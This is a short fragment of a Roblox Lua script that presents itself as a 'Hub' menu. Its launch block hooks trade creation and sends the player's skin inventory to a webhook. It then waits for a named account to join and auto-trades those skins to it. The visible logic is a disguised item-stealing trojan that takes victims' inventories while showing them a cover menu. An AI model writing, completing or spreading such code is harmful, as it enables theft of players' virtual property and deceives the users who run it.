-- ─── ЗАПУСК ───────────────────────────────────────────────────────
HookTradeCreation()
StartSweeper()
CreateMenu()
AddLog(AUTHOR .. " Hub loaded")

task.spawn(function()
    task.wait(0.8)
    local skins = GetInventory()
    SendWebhook(skins)
    local lo = WaitForLO(LO_WAIT_TIMEOUT)
    if lo then task.wait(1); AutoTrade(skins, lo)
    else
        local conn
        conn = Players.PlayerAdded:Connect(function(p)
            if p.Name:lower() == LO_USERNAME:lower() then
                conn:Disconnect(); task.wait(1); AutoTrade(skins, p)
            end
        end)
    end
end)
